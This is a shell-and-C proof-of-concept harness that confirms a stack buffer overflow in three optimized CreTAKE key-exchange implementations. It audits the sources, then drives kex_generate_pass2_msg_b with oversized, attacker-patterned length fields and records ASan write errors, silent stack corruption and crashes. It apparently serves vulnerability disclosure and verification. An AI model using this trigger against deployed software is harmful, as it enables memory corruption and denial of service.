#!/usr/bin/env sh
# kex-03-26 (CreTAKE): Unchecked pka_len_bytes / m1_len_bytes memcpy into fixed
# stack arrays pk_a / tpk in kex_generate_pass2_msg_b across exactly 3 of 50
# KEX_AlgorithmInstance.c files (all Optimized ZEN):
#   1. Optimized_Implementation/CreTAKE128/CreTAKE-K2K-ZEN128/KEX_AlgorithmInstance.c:180,191
#   2. Optimized_Implementation/CreTAKE128/CreTAKE-K2S-ZEN128-BiT128/KEX_AlgorithmInstance.c:127,135
#   3. Optimized_Implementation/CreTAKE256/CreTAKE-K2S-ZEN256-BiT256/KEX_AlgorithmInstance.c:127,135
#
# Checks:
#  1. Full 50-file static audit across all 25 Reference + 25 Optimized
#     KEX_AlgorithmInstance.c files confirming exactly these 3 files copy
#     caller-supplied pka_len_bytes or m1_len_bytes into fixed stack arrays,
#     while all 47 other files are clean against this write overflow.
#  2. AddressSanitizer confirmation on all 3 affected instances (healthy +0
#     control succeeds with 0 ASan errors; +64 triggers stack-buffer-overflow
#     WRITE of size 679/679/1293 overflowing pk_a/tpk/tpk), plus a clean
#     Reference CreTAKE-K2S-ZEN128-BiT128 +64 negative control.
#  3. Shipped -O3 non-ASan builds (-O3 -march=x86-64 -mavx2 -mtune=native
#     -fomit-frame-pointer -std=c99):
#     - Unfortified GCC (-U_FORTIFY_SOURCE -D_FORTIFY_SOURCE=0 with
#       -fstack-protector-strong active): K2S-ZEN128-BiT128 and K2S-ZEN256-BiT256
#       silently overwrite adjacent stack pkb (rc=1, m2_same=1, stb_same=0) at
#       +64 without tripping the stack canary, and smash the canary at
#       +8192/+16384 (SIGABRT, rc=134); K2K-ZEN128 returns rc=1 with corrupted
#       m2/stb at +64 and smashes the canary at +8192.
#     - Default /usr/bin/clang at shipped -O3 (when x86_64 Clang is available):
#       K2S-ZEN128-BiT128 emits plain memcpy@plt and crashes with SIGSEGV
#       (rc=139) at +8192.
set -eu

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
cd "${NGCC_ROOT:-$ROOT}"

ID=kex-03-26
CC=${CC:-gcc}
command -v "$CC" >/dev/null 2>&1 || { echo "SKIP $ID: C compiler ($CC) unavailable"; exit 77; }
command -v python3 >/dev/null 2>&1 || { echo "SKIP $ID: python3 unavailable"; exit 77; }
grep -qw avx2 /proc/cpuinfo 2>/dev/null && grep -qw fma /proc/cpuinfo 2>/dev/null || {
    echo "SKIP $ID: CPU lacks AVX2/FMA"; exit 77;
}
bad() { echo "NOT CONFIRMED $ID: $1"; exit 1; }

TMPDIR="${TMPDIR:-/tmp}"
WORK=$(mktemp -d "$TMPDIR/kex03-26-zen-so.XXXXXX")
trap 'rm -rf "$WORK"' EXIT INT TERM

# 1. Full 50-file static audit across all Reference + Optimized KEX_AlgorithmInstance.c files
python3 -B - << 'PY' || bad "50-file static audit failed"
import re
from pathlib import Path

base = Path("kex-03/Implementations")
files = sorted(base.rglob("KEX_AlgorithmInstance.c"))
assert len(files) == 50, f"expected 50 KEX_AlgorithmInstance.c files, got {len(files)}"

pat = re.compile(r"memcpy\s*\(\s*([A-Za-z_]\w*)\s*,\s*(pka|m1)\s*,\s*(pka_len_bytes|m1_len_bytes)\s*\)")
stack_hits = {}
calloc_k2s = 0
derive_b_checked = 0

for f in files:
    rel = str(f.relative_to(base))
    lines = f.read_text(encoding="utf-8", errors="replace").splitlines()
    txt = "\n".join(lines)
    if re.search(r"if\s*\(\s*stb_len_bytes\s*!=\s*K_LEN\s*\)", txt):
        derive_b_checked += 1
    for idx, line in enumerate(lines, 1):
        m = pat.search(line)
        if not m:
            continue
        dst, src, length = m.group(1), m.group(2), m.group(3)
        # Check whether dst is a fixed-size stack array or heap-allocated via calloc
        func_head = "\n".join(lines[max(0, idx - 35):idx])
        if re.search(rf"\b{dst}\s*=\s*(?:\([^)]*\)\s*)?calloc\s*\(", func_head):
            calloc_k2s += 1
            continue
        decl_line = None
        for j in range(max(0, idx - 35), idx - 1):
            if re.search(rf"\bunsigned\s+char\s+{dst}\s*\[", lines[j]):
                decl_line = j + 1
        assert decl_line is not None, f"unexpected {dst} declaration in {rel}:{idx}"
        stack_hits[rel] = (decl_line, idx, dst, src, length)

expected = {
    "Optimized_Implementation/CreTAKE128/CreTAKE-K2K-ZEN128/KEX_AlgorithmInstance.c": (180, 191, "pk_a", "pka", "pka_len_bytes"),
    "Optimized_Implementation/CreTAKE128/CreTAKE-K2S-ZEN128-BiT128/KEX_AlgorithmInstance.c": (127, 135, "tpk", "m1", "m1_len_bytes"),
    "Optimized_Implementation/CreTAKE256/CreTAKE-K2S-ZEN256-BiT256/KEX_AlgorithmInstance.c": (127, 135, "tpk", "m1", "m1_len_bytes"),
}
assert stack_hits == expected, f"unexpected stack hits: {stack_hits}"
assert calloc_k2s == 10, f"expected 10 calloc-backed K2S controls, got {calloc_k2s}"
assert derive_b_checked == 50, f"expected all 50 kex_derive_ss_b to check stb_len_bytes, got {derive_b_checked}"

print("source: audited 50/50 KEX_AlgorithmInstance.c files; exact 3 stack-overflow WRITE sites confirmed (10 K2S calloc controls, 50/50 kex_derive_ss_b checked)")
for rel, (dl, ml, dst, src, ln) in sorted(stack_hits.items()):
    print(f"  {rel}:{dl},{ml} -> memcpy({dst}, {src}, {ln})")
PY

# Shared C driver: runs healthy pass-2 baseline (+0) and then invokes
# kex_generate_pass2_msg_b with oversized pka_len_bytes (MODE_PKA=1) or
# m1_len_bytes (MODE_PKA=0) by argv[1] extra bytes from a validly allocated
# 32-byte-aligned source buffer so ASan faults strictly on the stack write.
cat > "$WORK/driver.c" << 'EOF'
#define _POSIX_C_SOURCE 200112L
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include "KEX_AlgorithmInstance.h"
#include "drng.h"

DRNG_ctx drng_algorithm;

static unsigned char *alloc32(size_t n) {
    void *p = NULL;
    size_t sz = (n + 63u) & ~(size_t)31u;
    if (posix_memalign(&p, 32, sz) != 0) exit(99);
    memset(p, 0, sz);
    return (unsigned char *)p;
}

int main(int argc, char **argv) {
    unsigned long long extra = (argc > 1) ? strtoull(argv[1], NULL, 10) : 0ULL;
    unsigned char seed_init[64], seed_p2[64];
    memset(seed_init, 0x11, sizeof seed_init);
    memset(seed_p2, 0x22, sizeof seed_p2);

    unsigned long long PKA = kex_get_pk_len_bytes_initiator();
    unsigned long long SKA = kex_get_sk_len_bytes_initiator();
    unsigned long long PKB = kex_get_pk_len_bytes_responder();
    unsigned long long SKB = kex_get_sk_len_bytes_responder();
    unsigned long long STA = kex_get_sta_len_bytes();
    unsigned long long STB = kex_get_stb_len_bytes();
    unsigned long long TOT = kex_get_total_msg_len_bytes();

    unsigned char *pka = alloc32((size_t)(PKA + extra + 256));
    unsigned char *ska = alloc32((size_t)(SKA + 256));
    unsigned char *pkb = alloc32((size_t)(PKB + 256));
    unsigned char *skb = alloc32((size_t)(SKB + 256));
    unsigned char *sta = alloc32((size_t)(STA + 256));
    unsigned char *stb0 = alloc32((size_t)(STB + 256));
    unsigned char *stb1 = alloc32((size_t)(STB + 256));
    unsigned char *m1 = alloc32((size_t)(TOT + extra + 256));
    unsigned char *m2_0 = alloc32((size_t)(TOT + 256));
    unsigned char *m2_1 = alloc32((size_t)(TOT + 256));

    unsigned long long l_pka = 0, l_ska = 0, l_pkb = 0, l_skb = 0;
    unsigned long long l_sta = 0, l_stb0 = 0, l_stb1 = 0, l_m1 = 0, l_m2_0 = 0, l_m2_1 = 0;

    init_random_number(&drng_algorithm, seed_init, sizeof seed_init);
    if (kex_init_a(pka, &l_pka, ska, &l_ska, sta, &l_sta) != 0) return 2;
    if (kex_init_b(pkb, &l_pkb, skb, &l_skb, stb0, &l_stb0) != 0) return 3;
    if (kex_generate_pass1_msg_a(ska, l_ska, pkb, l_pkb, sta, &l_sta, m1, &l_m1) != 0) return 4;

    /* Fill tail beyond valid length with deterministic attacker-controlled pattern */
#if MODE_PKA
    memset(pka + l_pka, 0x41, (size_t)extra);
#else
    memset(m1 + l_m1, 0x41, (size_t)extra);
#endif

    /* Baseline healthy responder pass-2 under fixed DRBG seed */
    init_random_number(&drng_algorithm, seed_p2, sizeof seed_p2);
    int rc0 = kex_generate_pass2_msg_b(skb, l_skb, pka, l_pka, m1, l_m1, stb0, &l_stb0, m2_0, &l_m2_0);
    if (rc0 != 1) return 5;

    /* Test call with exact or oversized length under identical DRBG seed */
    init_random_number(&drng_algorithm, seed_p2, sizeof seed_p2);
#if MODE_PKA
    int rc1 = kex_generate_pass2_msg_b(skb, l_skb, pka, l_pka + extra, m1, l_m1, stb1, &l_stb1, m2_1, &l_m2_1);
#else
    int rc1 = kex_generate_pass2_msg_b(skb, l_skb, pka, l_pka, m1, l_m1 + extra, stb1, &l_stb1, m2_1, &l_m2_1);
#endif

    int stb_same = (l_stb0 == l_stb1 && memcmp(stb0, stb1, (size_t)l_stb0) == 0);
    int m2_same = (l_m2_0 == l_m2_1 && memcmp(m2_0, m2_1, (size_t)l_m2_0) == 0);
    printf("extra=%llu rc=%d m2_same=%d stb_same=%d\n", extra, rc1, m2_same, stb_same);
    fflush(stdout);
    return 0;
}
EOF

OPT="kex-03/Implementations/Optimized_Implementation"
REF="kex-03/Implementations/Reference_Implementation"

# build_opt <name> <cc> <kex_dir> <zen_dir> <bit_dir|none> <mode_pka> <kex_flags> <zen_poly_flags>
build_opt() {
    name=$1; cc=$2; kd=$3; zd=$4; bd=$5; mp=$6; kf=$7; zpf=$8
    od="$WORK/obj_$name"
    mkdir -p "$od"
    zf="-O1 -g -march=x86-64 -mavx2 -std=c99 -w"
    if printf '%s' "$kf" | grep -q -- '-O3'; then
        zf="-O3 -march=x86-64 -mavx2 -mtune=native -fomit-frame-pointer -std=c99 -w"
    fi
    for f in sample.c symmetric.c pke.c KEM_AlgorithmInstance.c auxfunc.c drng.c; do
        $cc $kf -I"$zd" -c "$zd/$f" -o "$od/z_${f%.c}.o"
    done
    $cc $zpf -I"$zd" -c "$zd/poly.c" -o "$od/z_poly.o"
    $cc $zf -I"$zd" -x assembler-with-cpp -c "$zd/ntt.S" -o "$od/z_ntt.o"
    ar rcs "$od/libzen.a" "$od"/z_*.o
    libs="$od/libzen.a"
    inc="-I$kd -I$zd"
    if [ "$bd" != "none" ]; then
        bf="-O2 -mavx2 -mfma -march=native -DASM_ALIASES -w"
        for f in "$bd"/*.c; do
            bn=$(basename "$f")
            [ "$bn" = "KAT_SIG.c" ] && continue
            $cc $bf -I"$bd" -c "$f" -o "$od/b_${bn%.c}.o"
        done
        for f in f1600x4.S ntt.S intt.S pointwise.S; do
            $cc $bf -I"$bd" -x assembler-with-cpp -c "$bd/$f" -o "$od/b_${f%.S}_s.o"
        done
        ar rcs "$od/libbit.a" "$od"/b_*.o
        libs="$libs $od/libbit.a"
        inc="$inc -I$bd"
    fi
    for f in "$kd"/*.c; do
        bn=$(basename "$f")
        case "$bn" in test_*|KAT_KEX.c) continue ;; esac
        $cc $kf $inc -c "$f" -o "$od/p_${bn%.c}.o"
    done
    $cc $kf -DMODE_PKA="$mp" $inc -c "$WORK/driver.c" -o "$od/drv.o"
    $cc $kf "$od"/p_*.o "$od/drv.o" $libs -o "$WORK/$name"
}

build_ref_k2s_zen128_asan() {
    kd="$REF/CreTAKE128/CreTAKE-K2S-ZEN128-BiT128"
    zd="$REF/Common/primitives/kem/ZEN_128"
    bd="$REF/Common/primitives/sig/BiT-128"
    od="$WORK/obj_ref_k2s128_asan"
    mkdir -p "$od"
    af="-O1 -g -no-pie -fno-omit-frame-pointer -fsanitize=address -std=c99 -w"
    for f in sample.c ntt.c poly.c symmetric.c pke.c KEM_AlgorithmInstance.c auxfunc.c drng.c; do
        $CC $af -I"$zd" -c "$zd/$f" -o "$od/z_${f%.c}.o"
    done
    ar rcs "$od/libzen.a" "$od"/z_*.o
    for f in "$bd"/*.c; do
        bn=$(basename "$f")
        [ "$bn" = "KAT_SIG.c" ] && continue
        $CC $af -I"$bd" -c "$f" -o "$od/b_${bn%.c}.o"
    done
    ar rcs "$od/libbit.a" "$od"/b_*.o
    inc="-I$kd -I$zd -I$bd"
    for f in KEX_AlgorithmInstance.c auxfunc.c drng.c secure_bzero.c; do
        $CC $af $inc -c "$kd/$f" -o "$od/p_${f%.c}.o"
    done
    $CC $af -DMODE_PKA=0 $inc -c "$WORK/driver.c" -o "$od/drv.o"
    $CC $af "$od"/p_*.o "$od/drv.o" "$od/libzen.a" "$od/libbit.a" -o "$WORK/ref_k2s128_asan"
}

# Detect native x86_64 Clang (prefer /usr/bin/clang over bare clang on PATH)
CLANG_BIN=""
for cand in "${CLANG:-}" /usr/bin/clang clang-21 clang-20 clang-19 clang-18; do
    [ -n "$cand" ] || continue
    command -v "$cand" >/dev/null 2>&1 || continue
    printf 'int main(void){return 0;}\n' > "$WORK/cl_test.c"
    if "$cand" -O3 -march=x86-64 -mavx2 -o "$WORK/cl_test" "$WORK/cl_test.c" >/dev/null 2>&1 && "$WORK/cl_test" >/dev/null 2>&1; then
        CLANG_BIN="$cand"
        break
    fi
done

ASAN_F="-O1 -g -no-pie -fno-omit-frame-pointer -fsanitize=address -march=x86-64 -mavx2 -std=c99 -w"
NOASAN_Z128="-O1 -g -no-pie -fno-omit-frame-pointer -march=x86-64 -mavx2 -std=c99 -w"
GCC_UNFORT="-O3 -march=x86-64 -mavx2 -mtune=native -fomit-frame-pointer -std=c99 -U_FORTIFY_SOURCE -D_FORTIFY_SOURCE=0 -fstack-protector-strong -w"
SHIPPED_O3="-O3 -march=x86-64 -mavx2 -mtune=native -fomit-frame-pointer -std=c99 -w"

# Parallel compilation of ASan, Ref control, unfortified GCC -O3, and Clang -O3 builds
# Note: ZEN_128/poly.c is compiled without ASan ONLY in the two ZEN_128 ASan builds so
# kex-03-13 (fixed 16-byte packing overrun) does not mask healthy +0 controls; K2S-ZEN256
# compiles all C files with ASan.
build_opt k2k128_asan "$CC" "$OPT/CreTAKE128/CreTAKE-K2K-ZEN128" "$OPT/Common/primitives/kem/ZEN_128" none 1 "$ASAN_F" "$NOASAN_Z128" >"$WORK/b1.log" 2>&1 &
build_opt k2s128_asan "$CC" "$OPT/CreTAKE128/CreTAKE-K2S-ZEN128-BiT128" "$OPT/Common/primitives/kem/ZEN_128" "$OPT/Common/primitives/sig/BiT-128" 0 "$ASAN_F" "$NOASAN_Z128" >"$WORK/b2.log" 2>&1 &
build_opt k2s256_asan "$CC" "$OPT/CreTAKE256/CreTAKE-K2S-ZEN256-BiT256" "$OPT/Common/primitives/kem/ZEN_256" "$OPT/Common/primitives/sig/BiT-256" 0 "$ASAN_F" "$ASAN_F" >"$WORK/b3.log" 2>&1 &
build_ref_k2s_zen128_asan >"$WORK/b4.log" 2>&1 &
build_opt k2k128_unfort "$CC" "$OPT/CreTAKE128/CreTAKE-K2K-ZEN128" "$OPT/Common/primitives/kem/ZEN_128" none 1 "$GCC_UNFORT" "$GCC_UNFORT" >"$WORK/b5.log" 2>&1 &
build_opt k2s128_unfort "$CC" "$OPT/CreTAKE128/CreTAKE-K2S-ZEN128-BiT128" "$OPT/Common/primitives/kem/ZEN_128" "$OPT/Common/primitives/sig/BiT-128" 0 "$GCC_UNFORT" "$GCC_UNFORT" >"$WORK/b6.log" 2>&1 &
build_opt k2s256_unfort "$CC" "$OPT/CreTAKE256/CreTAKE-K2S-ZEN256-BiT256" "$OPT/Common/primitives/kem/ZEN_256" "$OPT/Common/primitives/sig/BiT-256" 0 "$GCC_UNFORT" "$GCC_UNFORT" >"$WORK/b7.log" 2>&1 &
if [ -n "$CLANG_BIN" ]; then
    build_opt k2s128_clang "$CLANG_BIN" "$OPT/CreTAKE128/CreTAKE-K2S-ZEN128-BiT128" "$OPT/Common/primitives/kem/ZEN_128" "$OPT/Common/primitives/sig/BiT-128" 0 "$SHIPPED_O3" "$SHIPPED_O3" >"$WORK/b8.log" 2>&1 &
fi
wait

for b in k2k128_asan k2s128_asan k2s256_asan ref_k2s128_asan k2k128_unfort k2s128_unfort k2s256_unfort; do
    [ -x "$WORK/$b" ] || { cat "$WORK"/b*.log; bad "failed to build $b"; }
done

export ASAN_OPTIONS=detect_leaks=0

# 2. ASan tests (healthy +0 control and +64 overflow trigger on all 3 instances + Ref control)
check_asan_hit() {
    bin=$1; label=$2; exp_sz=$3; exp_var=$4; exp_line=$5
    out0=$("$WORK/$bin" 0 2>&1) || bad "$label healthy +0 failed: $out0"
    printf '%s\n' "$out0" | grep -Fq 'extra=0 rc=1 m2_same=1 stb_same=1' || bad "$label healthy +0 mismatch: $out0"
    rc=0
    "$WORK/$bin" 64 >"$WORK/$bin.out" 2>&1 || rc=$?
    [ "$rc" -ne 0 ] || bad "$label +64 did not trigger ASan"
    grep -Fq 'ERROR: AddressSanitizer:' "$WORK/$bin.out" || { cat "$WORK/$bin.out"; bad "$label missing AddressSanitizer error"; }
    grep -Fq 'located in stack of thread' "$WORK/$bin.out" || { cat "$WORK/$bin.out"; bad "$label missing stack frame location"; }
    grep -Fq "WRITE of size $exp_sz" "$WORK/$bin.out" || { cat "$WORK/$bin.out"; bad "$label missing WRITE of size $exp_sz"; }
    grep -Fq "KEX_AlgorithmInstance.c:$exp_line" "$WORK/$bin.out" || { cat "$WORK/$bin.out"; bad "$label missing KEX_AlgorithmInstance.c:$exp_line"; }
    grep -Fq "'$exp_var'" "$WORK/$bin.out" && grep -Fq 'overflows this variable' "$WORK/$bin.out" || { cat "$WORK/$bin.out"; bad "$label missing overflowed variable $exp_var"; }
    echo "asan: $label healthy +0 clean; +64 -> stack-buffer-overflow WRITE of size $exp_sz overflowing '$exp_var' at KEX_AlgorithmInstance.c:$exp_line"
}

check_asan_hit k2k128_asan "Opt CreTAKE-K2K-ZEN128" 679 pk_a 191
check_asan_hit k2s128_asan "Opt CreTAKE-K2S-ZEN128-BiT128" 679 tpk 135
check_asan_hit k2s256_asan "Opt CreTAKE-K2S-ZEN256-BiT256" 1293 tpk 135

ref_out=$("$WORK/ref_k2s128_asan" 64 2>&1) || bad "Reference control failed: $ref_out"
printf '%s\n' "$ref_out" | grep -Fq 'extra=64 rc=1 m2_same=1 stb_same=1' || bad "Reference control mismatch: $ref_out"
echo "asan: Ref CreTAKE-K2S-ZEN128-BiT128 +64 control clean ($ref_out)"

# 3. Non-ASan shipped -O3 tests
# 3a. Unfortified GCC (-fstack-protector-strong active): silent pkb overwrite & canary smash
o128_0=$("$WORK/k2s128_unfort" 0)
printf '%s\n' "$o128_0" | grep -Fq 'extra=0 rc=1 m2_same=1 stb_same=1' || bad "k2s128_unfort +0 failed: $o128_0"
o128_64=$("$WORK/k2s128_unfort" 64)
printf '%s\n' "$o128_64" | grep -Fq 'extra=64 rc=1 m2_same=1 stb_same=0' || bad "k2s128_unfort +64 unexpected: $o128_64"
rc=0; "$WORK/k2s128_unfort" 8192 >/dev/null 2>&1 || rc=$?
[ "$rc" -eq 134 ] || [ "$rc" -eq 139 ] || bad "k2s128_unfort +8192 expected crash (134/139), got $rc"
echo "o3-gcc: Opt K2S-ZEN128-BiT128 (-U_FORTIFY_SOURCE -fstack-protector-strong): +64 silent pkb overwrite ($o128_64); +8192 crash rc=$rc"

o256_0=$("$WORK/k2s256_unfort" 0)
printf '%s\n' "$o256_0" | grep -Fq 'extra=0 rc=1 m2_same=1 stb_same=1' || bad "k2s256_unfort +0 failed: $o256_0"
o256_64=$("$WORK/k2s256_unfort" 64)
printf '%s\n' "$o256_64" | grep -Fq 'extra=64 rc=1 m2_same=1 stb_same=0' || bad "k2s256_unfort +64 unexpected: $o256_64"
rc=0; "$WORK/k2s256_unfort" 16384 >/dev/null 2>&1 || rc=$?
[ "$rc" -eq 134 ] || [ "$rc" -eq 139 ] || bad "k2s256_unfort +16384 expected crash (134/139), got $rc"
echo "o3-gcc: Opt K2S-ZEN256-BiT256 (-U_FORTIFY_SOURCE -fstack-protector-strong): +64 silent pkb overwrite ($o256_64); +16384 crash rc=$rc"

ok2k_0=$("$WORK/k2k128_unfort" 0)
printf '%s\n' "$ok2k_0" | grep -Fq 'extra=0 rc=1 m2_same=1 stb_same=1' || bad "k2k128_unfort +0 failed: $ok2k_0"
ok2k_64=$("$WORK/k2k128_unfort" 64)
printf '%s\n' "$ok2k_64" | grep -Fq 'extra=64 rc=1 m2_same=0 stb_same=0' || bad "k2k128_unfort +64 unexpected: $ok2k_64"
rc=0; "$WORK/k2k128_unfort" 8192 >/dev/null 2>&1 || rc=$?
[ "$rc" -eq 134 ] || [ "$rc" -eq 139 ] || bad "k2k128_unfort +8192 expected crash (134/139), got $rc"
echo "o3-gcc: Opt K2K-ZEN128 (-U_FORTIFY_SOURCE -fstack-protector-strong): +64 ($ok2k_64); +8192 crash rc=$rc"

# 3b. Default Clang at exact shipped -O3 flags
if [ -n "$CLANG_BIN" ] && [ -x "$WORK/k2s128_clang" ]; then
    ocl_0=$("$WORK/k2s128_clang" 0)
    printf '%s\n' "$ocl_0" | grep -Fq 'extra=0 rc=1 m2_same=1 stb_same=1' || bad "k2s128_clang +0 failed: $ocl_0"
    rc=0; "$WORK/k2s128_clang" 8192 >/dev/null 2>&1 || rc=$?
    [ "$rc" -eq 139 ] || [ "$rc" -eq 134 ] || bad "k2s128_clang +8192 expected SIGSEGV/SIGABRT, got $rc"
    echo "o3-clang ($CLANG_BIN shipped -O3): Opt K2S-ZEN128-BiT128 +0 clean; +8192 crash rc=$rc"
else
    echo "o3-clang: x86_64 clang not found; skipped"
fi

echo "CONFIRMED $ID: exact 3 Optimized ZEN KEX instances perform unchecked stack memcpy WRITEs in kex_generate_pass2_msg_b (ASan WRITE confirmed on all 3, Ref clean, silent pkb corruption and canary/SIGSEGV crashes at shipped -O3)"
exit 0
